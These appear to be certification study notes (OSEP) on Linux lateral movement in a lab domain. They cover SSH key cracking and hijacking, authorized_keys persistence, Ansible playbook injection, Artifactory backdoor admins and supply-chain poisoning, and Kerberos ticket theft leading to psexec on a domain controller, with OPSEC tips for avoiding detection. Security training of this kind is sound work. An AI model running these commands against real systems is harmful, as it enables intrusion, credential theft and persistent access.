# Detailed Summary: Linux Lateral Movement — Key Points for OSEP

## Core Concept

Linux hosts are commonly used for web/database servers and infrastructure support. Lateral movement on Linux differs significantly from Windows: it relies on SSH keys, active session hijacking, DevOps automation tools (Ansible, Artifactory), and Kerberos rather than NTLM/Kerberos ticket reuse via SMB/RPC. Many techniques require elevated privileges (root/sudo), but some work from unprivileged accounts.

## Lab Setup Reference

```text
controller: 192.168.120.40
linuxvictim: 192.168.120.45
dc01.corp1.com: 192.168.120.5
```

---

## 1. Lateral Movement with SSH

SSH is the primary communication method between Linux machines. Most systems use public key authentication instead of passwords.

### SSH Key Basics
- Public key stored in `~/.ssh/authorized_keys` on the target server
- Private key stored in `~/.ssh/` on the client system
- Private keys are prime targets for lateral movement
- Standard key permissions: `600`
- Default key name: `id_rsa`

### Finding Private Keys

```bash
find /home/ -name "id_rsa"
```

- Look for keys with weak permissions (no root needed)
- With root, inspect all user home directories for non-standard key names (e.g., `svuser.key`)
- Check `~/.bash_history` for how keys were used:

```bash
tail .bash_history
# Example: ssh -i ./svuser.key svuser@controller
```

- Check `~/.ssh/known_hosts` — may be hashed (`HashKnownHosts` enabled in `/etc/ssh/ssh_config`), which limits usefulness
- Check `/etc/passwd` to see if the key's user exists locally (if not, it's for another host)

### Checking for Passphrase Protection

```bash
cat svuser.key
```

- If headers `Proc-Type: 4,ENCRYPTED` and `DEK-Info: AES-128-CBC,...` are present → key is passphrase-protected
- If headers are absent → key is unprotected and usable immediately
- Safer than attempting SSH login (which may trigger logs/alerts)

### Cracking SSH Key Passphrases

The passphrase check is client-side, so it can be cracked offline:

```bash
# Convert key to JTR format
python /usr/share/john/ssh2john.py svuser.key > svuser.hash

# Crack with John the Ripper
sudo john --wordlist=/usr/share/wordlists/rockyou.txt ./svuser.hash
```

Hashcat also supports SSH key cracking (GPU-accelerated).

### Using the Key

```bash
# Key permissions must be 600
ssh -i ./svuser.key svuser@controller
```

Best practice for OPSEC: connect from the compromised host (`linuxvictim`) rather than from Kali, to avoid alerts.

### SSH Persistence via authorized_keys

Insert your public key into a user's `~/.ssh/authorized_keys`. Requires write access (typically `644` permissions — only owner and root can write).

Workflow:

1. Generate keypair on Kali: `ssh-keygen`
2. Copy `id_rsa.pub` content
3. Append to target's authorized_keys:

```bash
echo "ssh-rsa AAAAB3Nza... kali@kali" >> /home/linuxvictim/.ssh/authorized_keys
```

4. SSH back from Kali without password:

```bash
ssh linuxvictim@linuxvictim
```

Normally `ssh-copy-id` is used for this, but with write access you can append directly.

---

## 2. SSH Hijacking with ControlMaster

SSH hijacking = using an existing SSH connection to gain access to another machine. Similar to taking over an RDP session on Windows.

### ControlMaster Concept
- Allows sharing multiple SSH sessions over a single network connection
- Configured in `~/.ssh/config` (user-level) or `/etc/ssh/ssh_config` (system-wide)
- Key point: If you have write access to a user's `~/.ssh/config`, you can enable ControlMaster for them and create an attack vector

### Configuration

Create `~/.ssh/config` with:

```text
Host *
        ControlPath ~/.ssh/controlmaster/%r@%h:%p
        ControlMaster auto
        ControlPersist 10m
```

- `ControlPath`: where the socket file is created (must create the directory)
- `ControlMaster auto`: use existing sockets when possible, else start new connection
- `ControlPersist 10m`: keep socket open for 10 minutes after last connection (or `yes` for indefinitely)
- Default concurrent connections: `MaxSessions` in `/etc/ssh/ssh_config` (default 10)

### Required Setup

```bash
chmod 644 ~/.ssh/config
mkdir ~/.ssh/controlmaster
```

### Attack Scenario 1 — Same User with Open Socket

1. Legitimate user connects from `controller` → `linuxvictim` (creates socket `offsec@linuxvictim:22`)
2. Attacker (same user `offsec`) simply runs:

```bash
ssh offsec@linuxvictim
```

No password prompt — session is hijacked.

### Attack Scenario 2 — Root with Open Socket

- Legitimate user's session remains open
- Attacker has root on the intermediate host
- Hijack using `-S` (socket) parameter:

```bash
ssh -S /home/offsec/.ssh/controlmaster/offsec@linuxvictim:22 offsec@linuxvictim
```

No password prompt.

### Limitation

ControlMaster hijacking is restricted to downstream servers the victim already has an open connection to.

---

## 3. SSH Hijacking with SSH-Agent and Agent Forwarding

### Concept
- **SSH-Agent**: caches private keys so passphrases don't need re-entry on every connection
- **SSH Agent Forwarding**: lets you use the SSH-Agent on an intermediate server as if it were local — passes key challenge requests back through the agent to the originating client
- Advantage over ControlMaster: not restricted to the victim's existing open connections — you can SSH to any downstream server the victim's key can access

### Normal Setup

1. Generate keypair with passphrase
2. Copy public key to both intermediate and destination servers:

```bash
ssh-copy-id -i ~/.ssh/id_rsa.pub offsec@controller
ssh-copy-id -i ~/.ssh/id_rsa.pub offsec@linuxvictim
```

3. Enable agent forwarding on client (`~/.ssh/config`):

```text
ForwardAgent yes
```

4. Allow agent forwarding on intermediate server (`/etc/ssh/sshd_config`):

```text
AllowAgentForwarding yes
```

5. Start agent and add key:

```bash
eval `ssh-agent`
ssh-add
```

6. Connect: `ssh offsec@controller` then `ssh offsec@linuxvictim` (no passphrase for second hop)

### Attack Scenario 1 — Compromised Unprivileged User

- Compromise a user's account who has an active SSH session to the intermediate server
- Simply SSH through the intermediate server:

```bash
ssh offsec@controller
ssh offsec@linuxvictim   # No passphrase needed — agent forwarding handles it
```

Works without possessing the private key.

### Attack Scenario 2 — Root on Intermediate Server

1. Find victim's open SSH-Agent socket:

```bash
ps aux | grep ssh
pstree -p offsec | grep ssh
```

2. Read process environment to find socket:

```bash
cat /proc/<PID>/environ
# Look for: SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.<PID>
```

3. Use the victim's socket as your own:

```bash
SSH_AUTH_SOCK=/tmp/ssh-7OgTFiQJhL/agent.16380 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-7OgTFiQJhL/agent.16380 ssh offsec@linuxvictim
```

No password prompt — you're logged in as the victim.

### OSEP Key Takeaways
- ControlMaster hijacking = restricted to victim's existing open connections
- SSH-Agent forwarding hijacking = broader — any server the victim's key can access
- Root on intermediate server = can steal any user's agent socket via `SSH_AUTH_SOCK`
- Both require the victim to have an active SSH connection

---

## 4. DevOps — Ansible

### Concept
- DevOps tools like Ansible reconfigure systems, often with elevated privileges — valuable targets
- Ansible uses a "push" model: controller connects to registered "nodes" and runs "modules"
- Modules are Python scripts pushed to nodes, executed, then artifacts deleted
- Inventory located at `/etc/ansible/hosts`
- The Ansible account on nodes typically has root or sudo-level permissions
- Compromising the Ansible server or the configuration private key = complete compromise of all inventory nodes

### Ansible Setup in Lab

```text
[victims]
linuxvictim
```

`ansibleadm` user issues commands; same account exists on the victim with sudo rights and controller's public key in its `authorized_keys`.

### Enumerating Ansible
- Run `ansible` — if it returns usage, Ansible is present
- Check for `/etc/ansible` directory
- Check `/etc/passwd` for ansible-related usernames
- Check `/etc/ansible/hosts` for node lists
- Check syslog for Ansible-related log messages

### Ad-hoc Commands

One-off commands run on all/subset of inventory:

```bash
# Run as ansibleadm
ansible victims -a "whoami"
# → returns "ansibleadm"

# Run as root
ansible victims -a "whoami" --become
# → returns "root"
```

If you can run ad-hoc commands from the controller, you have backdoor root access to all inventory hosts (under common configurations).

### Ansible Playbooks

Written in YAML. More common than ad-hoc commands (repeatable, scripted). Can include `become: yes` to run as root.

Example (`/opt/playbooks/getinfo.yml`):

```yaml
---
- name: Get system info
  hosts: all
  gather_facts: true
  tasks:
    - name: Display info
      debug:
          msg: "The hostname is {{ ansible_hostname }} and the OS is {{ ansible_distribution }}"
```

Run with: `ansible-playbook getinfo.yml`

### Exploiting Playbooks for Credentials

If playbooks are world-readable, search for hardcoded credentials:

Plaintext in playbook:

```yaml
vars:
  ansible_become_pass: lab
```

→ Password is `lab` for the user specified in `become_user`.

Ansible Vault encrypted:

```yaml
ansible_become_pass: !vault |
    $ANSIBLE_VAULT;1.1;AES256
    <hex payload>
```

Cracking Vault password:

```bash
# Convert to crackable format
python3 /usr/share/john/ansible2john.py ./test.yml
# Output: test.yml:$ansible$0*0*<hash...>*

# Crack with Hashcat (type 16900)
hashcat testhash.txt --force --hash-type=16900 /usr/share/wordlists/rockyou.txt
```

Decrypting Vault content:

```bash
cat pw.txt | ansible-vault decrypt
# Prompts for vault password → outputs plaintext
```

> Note: the encrypted string must be in exact format (no leading whitespace) for `ansible2john.py` to parse.

### Weak Permissions on Playbooks

If playbooks are world-writable or writable via group membership:

- Inject tasks that will run next time the playbook executes
- Best practice: keep original functionality intact, add `become: yes`, tack on new tasks (more discreet than overwriting)

Example injected tasks to add root SSH key:

```yaml
- name: Create a directory if it does not exist
  file:
    path: /root/.ssh
    state: directory
    mode: '0700'
    owner: root
    group: root

- name: Create authorized keys if it does not exist
  file:
    path: /root/.ssh/authorized_keys
    state: touch
    mode: '0600'
    owner: root
    group: root

- name: Update keys
  lineinfile:
    path: /root/.ssh/authorized_keys
    line: "ssh-rsa AAAAB3Nza...Z86SOm..."
    insertbefore: EOF
```

→ After playbook runs, SSH as root from Kali: `ssh root@linuxvictim`

Running shell commands directly:

```yaml
- name: Run command
  shell: touch /tmp/mycreatedfile.txt
  async: 10
  poll: 0
```

- `async: 10` + `poll: 0` → run asynchronously without polling (fire and forget)
- `shell` → the command to run

### Sensitive Data Leakage via Ansible Modules

- Some modules log parameters to `/var/log/syslog`
- Exception: `no_log: true` prevents this (often not set)
- The `shell` module is a common culprit

Example: a MySQL backup playbook with hardcoded credentials:

```yaml
shell: mysql --user=root --password=hotdog123 --host=databaseserver ...
```

Check syslog:

```bash
cat /var/log/syslog
# Look for: ansible-command: Invoked with ... _raw_params=mysql --user=root --password=hotdog123 ...
```

Grep for keywords like `password` in `/var/log/syslog`. This reveals credentials to remote services (e.g., MySQL), enabling further pivoting.

### OSEP Key Takeaways
- Enumerate Ansible presence first (`ansible` command, `/etc/ansible`, `/etc/passwd`, syslog)
- If you have Ansible admin access → run ad-hoc commands or playbooks as root on all nodes
- If you have private key (no passphrase often) → SSH directly to nodes
- Non-root access: search readable playbooks for hardcoded credentials or Vault-encrypted strings
- World-writable playbooks → inject tasks → persistent root access on all nodes
- Syslog leakage: `grep password /var/log/syslog` can reveal service credentials

---

## 5. DevOps — Artifactory

### Concept
- Binary repository manager — stores software packages/binaries
- Acts as "single source of truth" for organizations
- Users with write access can place packages — prime target for supply chain compromise
- Trusted source → less scrutiny from users
- Open-source version installed at `/opt/jfrog` (start/stop with `artifactoryctl`)
- Web UI: `http://controller:8082/` (default: `admin`/`password123`)
- Default port for web interface: `8081`/`8082`
- Open-source version supports Gradle, Ivy, Maven, SBT, and Generic repo types
- Generic repo = simple file store (e.g., `generic-local`)
- Files stored by file hash, not by name — hard to identify and replace on disk
- Replacing binaries on disk doesn't change what Artifactory serves (integrity mechanisms)

### Enumerating Artifactory
- `ps aux | grep artifactory` (if you have shell access)
- Web interface on port 8081/8082 (externally accessible)
- Default credentials: `admin` / `password123` (change in real environments)

### Compromising Artifactory Backups

Open-source version creates database backups at:

```text
/opt/jfrog/artifactory/var/backup/access/
```

JSON format, contains usernames + bcrypt-hashed passwords:

```json
{
    "username" : "developer",
    "password" : "bcrypt$$2a$08$f8KU00P7kdOfTYFUmes1/eoBs4E1GTqg4URs1rEceQv1V8vHs0OVm"
}
```

Crack with John or Hashcat:

```bash
sudo john derbyhash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# → password123
```

### Compromising Artifactory's Database

- Default database: Apache Derby (open-source version)
- Larger orgs may use Postgres (commercial version)
- DB location: `/opt/jfrog/artifactory/var/data/access/derby`
- Derby locks the database while running — safest approach: copy the DB and remove lock files

Steps:

```bash
mkdir /tmp/hackeddb
sudo cp -r /opt/jfrog/artifactory/var/data/access/derby /tmp/hackeddb
sudo chmod 755 /tmp/hackeddb/derby
sudo rm /tmp/hackeddb/derby/*.lck

# Connect using Derby tools (ij) with Artifactory's bundled Java
sudo /opt/jfrog/artifactory/app/third-party/java/bin/java -jar /opt/derby/db-derby-10.15.1.3-bin/lib/derbyrun.jar ij
```

In the `ij>` prompt:

```sql
connect 'jdbc:derby:/tmp/hackeddb/derby';
select * from access_users;
```

Derby default DB requires no username/password — relies on file permissions. Extract bcrypt hashes from `access_users` table, crack offline.

### Adding a Secondary Artifactory Admin Account (Backdoor)

Requires: write access to `/opt/jfrog/artifactory/var/etc/access` + ability to chmod + restart Artifactory.

Steps:

```bash
# Create bootstrap.creds (with sudo)
# Content: username@*=password
haxmin@*=haxhaxhax

sudo chmod 600 /opt/jfrog/artifactory/var/etc/access/bootstrap.creds

# Restart Artifactory
sudo /opt/jfrog/artifactory/app/bin/artifactoryctl stop
sudo /opt/jfrog/artifactory/app/bin/artifactoryctl start
```

Verify user creation:

```bash
sudo grep "Create admin user" /opt/jfrog/artifactory/var/log/console.log
# → [ACCESS BOOTSTRAP] Create admin user 'haxmin'
```

Log in with `haxmin` / `haxhaxhax`.

### Weaponization — Supply Chain

With admin access, deploy a backdoored binary to a repository. When users download/run it (via package update or direct download), they are compromised. Excellent for compromising many targets in a single effort.

### OSEP Key Takeaways
- Artifactory = high-impact supply chain target
- Enumerate via process list or web UI
- Backup files = easy bcrypt hash extraction
- Database copy = direct hash extraction (Derby: no auth needed)
- `bootstrap.creds` = quick admin backdoor (requires restart, some risk)
- With admin → deploy backdoored binaries → compromise all consumers

---

## 6. Kerberos on Linux

### How It Works
- Linux clients can authenticate to Active Directory via Kerberos
- AD users can log in to domain-joined Linux hosts with AD credentials
- Kerberos tickets stored in credential cache (ccache) file
- Location set via `KRB5CCNAME` environment variable
- Typical format: `/tmp/krb5cc_<uid>_<randomstring>`

### Normal Kerberos Usage

```bash
# SSH to domain-joined host with AD creds
ssh administrator@corp1.com@linuxvictim

# Find ccache file
env | grep KRB5CCNAME
# → KRB5CCNAME=FILE:/tmp/krb5cc_607000500_3aeIA5

# Request TGT
kinit
# Prompts for AD password

# List tickets
klist
# Shows krbtgt/CORP1.COM@CORP1.COM TGT

# Destroy tickets
kdestroy
```

### Enumerating SPNs with Kerberos

```bash
ldapsearch -Y GSSAPI -H ldap://dc01.corp1.com -D "Administrator@CORP1.COM" -W -b "dc=corp1,dc=com" "servicePrincipalName=*" servicePrincipalName
```

- `-Y GSSAPI` forces Kerberos authentication
- Hit Enter at the LDAP password prompt to use Kerberos
- Returns all SPNs (e.g., `MSSQLSvc/DC01.corp1.com:1433`, `TERMSRV/DC01`)

### Requesting Service Tickets

```bash
kvno MSSQLSvc/DC01.corp1.com:1433
# → kvno = 2

klist   # Verify service ticket is in cache
```

### Attack 1 — Stealing Keytab Files

Keytab = file containing a Kerberos principal name + encrypted keys. Allows passwordless authentication on the principal's behalf. Common in cron scripts for automated access.

Finding keytabs:
- Check `/etc/crontab` and other cron configs for scripts
- Examine those scripts for keytab usage
- Keytab paths may reveal which users are associated with which keytabs
- Check for weak permissions (users sometimes share keytabs)

Creating a keytab (for demonstration):

```bash
ktutil
addent -password -p administrator@CORP1.COM -k 1 -e rc4-hmac
# Enter password
wkt /tmp/administrator.keytab
quit
```

Using a stolen keytab:

```bash
# Load tickets from keytab
kinit administrator@CORP1.COM -k -t /tmp/administrator.keytab

# Verify
klist
# → krbtgt/CORP1.COM@CORP1.COM

# Renew expired TGT (within renewal window)
kinit -R
```

Access resources as domain admin:

```bash
smbclient -k -U "CORP1.COM\administrator" //DC01.CORP1.COM/C$
# -k uses Kerberos
# → Access domain controller C$ as admin
```

### Attack 2 — Stealing Credential Cache (ccache) Files

Two scenarios:
1. Compromise active user's shell → use their current tickets directly
2. Copy the ccache file (requires privileged access, or if file is readable)

ccache file location: `/tmp/krb5cc_<uid>_<random>` — typically only owner-readable.

Steps:

```bash
# List ccache files
ls -al /tmp/krb5cc_*

# Example output:
# -rw------- offsec offsec 1430 /tmp/krb5cc_1000
# -rw------- administrator@corp1.com domain users@corp1.com 4016 /tmp/krb5cc_607000500_3aeIA5

# Copy victim's ccache (with sudo)
sudo cp /tmp/krb5cc_607000500_3aeIA5 /tmp/krb5cc_minenow
sudo chown offsec:offsec /tmp/krb5cc_minenow

# Clear old creds, point to new cache
kdestroy
export KRB5CCNAME=/tmp/krb5cc_minenow

# Verify
klist
# → Default principal: Administrator@CORP1.COM (victim's TGT)

# Request service tickets on victim's behalf
kvno MSSQLSvc/DC01.corp1.com:1433
```

### Using Kerberos with Impacket (from Kali)

Setup from Kali:

```bash
# Download stolen ccache
scp offsec@linuxvictim:/tmp/krb5cc_minenow /tmp/krb5cc_minenow
export KRB5CCNAME=/tmp/krb5cc_minenow

# Install Kerberos client utilities
sudo apt install krb5-user
# → Enter realm: corp1.com

# Add domain controller to /etc/hosts
# 192.168.120.5 CORP1.COM DC01.CORP1.COM

# Comment out proxy_dns in /etc/proxychains.conf
# (prevents DNS resolution issues through proxy)

# Set up SSH SOCKS tunnel from linuxvictim
ssh offsec@linuxvictim -D 9050
# -D defines the proxychains port (must match /etc/proxychains.conf)
```

> Important: The correct source IP must be the domain-joined host (`linuxvictim`) — hence the SOCKS proxy through it.

Impacket enumeration:

```bash
# List domain users
proxychains python3 /usr/share/doc/python3-impacket/examples/GetADUsers.py -all -k -no-pass -dc-ip 192.168.120.5 CORP1.COM/Administrator

# List SPNs (Kerberoastable)
proxychains python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py -k -no-pass -dc-ip 192.168.120.5 CORP1.COM/Administrator
```

Get SYSTEM shell on DC via psexec:

```bash
proxychains python3 /usr/share/doc/python3-impacket/examples/psexec.py Administrator@DC01.CORP1.COM -k -no-pass
# → nt authority\system
```

### OSEP Key Takeaways
- Kerberos on Linux = bridge into Windows AD
- Keytab files = passwordless auth → check `/etc/crontab` and scripts
- ccache files = steal tickets directly → set `KRB5CCNAME` to use them
- ccache files typically owner-only, but root can copy them
- Impacket + proxychains + SOCKS = use stolen Linux Kerberos tickets from Kali
- Must have domain-joined host as source IP → tunnel through it
- Comment out `proxy_dns` in proxychains config for Kerberos to work
- `GetADUsers.py` and `GetUserSPNs.py` for enumeration
- `psexec.py` with `-k -no-pass` for SYSTEM shell on DC

---

## OSEP Exam-Relevant Checklist — Linux Lateral Movement

### Before Moving
- Identify SSH keys (default and non-standard names, weak permissions)
- Check `~/.bash_history` for connection patterns and key usage
- Check `known_hosts` (may be hashed)
- Check for passphrase-protected keys → crack offline with JTR/Hashcat
- Check for active SSH sessions (ControlMaster sockets, SSH-Agent sockets)
- Check for Ansible/Artifactory/DevOps tooling
- Check for Kerberos artifacts (`/tmp/krb5cc_*`, keytabs, `KRB5CCNAME`)

### SSH Key Attacks
- `find /home/ -name "id_rsa"`
- `cat` the key → check for `Proc-Type: 4,ENCRYPTED`
- `ssh2john.py` → `john` → crack passphrase
- `ssh -i key user@target` (from compromised host, not Kali)
- Persistence: append public key to `~/.ssh/authorized_keys`

### Session Hijacking
- **ControlMaster**: check `~/.ssh/config` for ControlMaster settings; look for `~/.ssh/controlmaster/*` sockets; `ssh user@target` or `ssh -S <socket> user@target`
- **SSH-Agent**: `ps aux | grep ssh`, `pstree -p`, `cat /proc/<PID>/environ | grep SSH_AUTH_SOCK`, then `SSH_AUTH_SOCK=<socket> ssh user@target`

### Ansible
- `ansible` command, `/etc/ansible/hosts`, `/etc/passwd`, syslog
- Ad-hoc: `ansible <group> -a "command" --become`
- Playbooks: `ansible-playbook <file>`
- Hardcoded creds: grep for `ansible_become_pass`
- Vault: `ansible2john.py` → `hashcat -m 16900` → `ansible-vault decrypt`
- Writable playbooks: inject tasks (`become: yes`), get root on all nodes
- Syslog leakage: `grep password /var/log/syslog`

### Artifactory
- `ps aux | grep artifactory` or web UI on port 8081/8082
- Backups: `/opt/jfrog/artifactory/var/backup/access/*.json` → bcrypt hashes → crack
- DB: copy `/opt/jfrog/artifactory/var/data/access/derby` → remove `.lck` → `ij` tool → `select * from access_users`
- Backdoor: `bootstrap.creds` in `/opt/jfrog/artifactory/var/etc/access` → restart
- Weaponize: deploy backdoored binary → supply chain compromise

### Kerberos
- `env | grep KRB5CCNAME`
- `klist`, `kinit`, `kdestroy`, `kvno`, `ktutil`
- Keytabs: check crontabs, scripts, weak permissions
- `kinit user@REALM -k -t keytab`
- ccache: `ls -al /tmp/krb5cc_*`, copy as root, `export KRB5CCNAME=...`
- Impacket from Kali: `krb5-user`, `/etc/hosts`, `proxychains.conf` (comment `proxy_dns`), `ssh -D 9050`, then `proxychains python3 GetADUsers.py` / `GetUserSPNs.py` / `psexec.py`

### OPSEC Notes
- Connect through compromised hosts, not directly from Kali, to avoid alerts
- Check key passphrase offline rather than attempting SSH login (avoids logs)
- Injected Ansible tasks should preserve original functionality
- Artifactory backdoor requires restart (risk of downtime/corruption)
- `no_log: true` prevents syslog leakage (but often not set)
- Kerberos requires correct source IP → tunnel through domain-joined host

---

## Final OSEP Summary — Linux Lateral Movement

Choose the technique based on what you find on the compromised host:

- **Found SSH private key** → crack passphrase if needed → `ssh -i key user@target`
- **Have write access to `~/.ssh`** → add public key to `authorized_keys` → persistence
- **Victim has open SSH session + ControlMaster** → hijack via `ssh` or `ssh -S`
- **Victim has SSH-Agent forwarding active** → use their agent socket (root can steal via `SSH_AUTH_SOCK`)
- **Found Ansible** → check playbooks for creds, exploit writable playbooks, run ad-hoc commands if admin, check syslog for leaked creds
- **Found Artifactory** → extract hashes from backups/DB, add backdoor admin via `bootstrap.creds`, deploy backdoored binary
- **Found Kerberos** → steal keytabs (check crontabs), steal ccache files (root), use Impacket + proxychains from Kali for AD enumeration and psexec

The most important OSEP skills for Linux are: SSH key theft and passphrase cracking, session hijacking (ControlMaster + SSH-Agent), DevOps tool abuse (Ansible + Artifactory), and Kerberos ticket/keytab theft for pivoting into Windows AD.
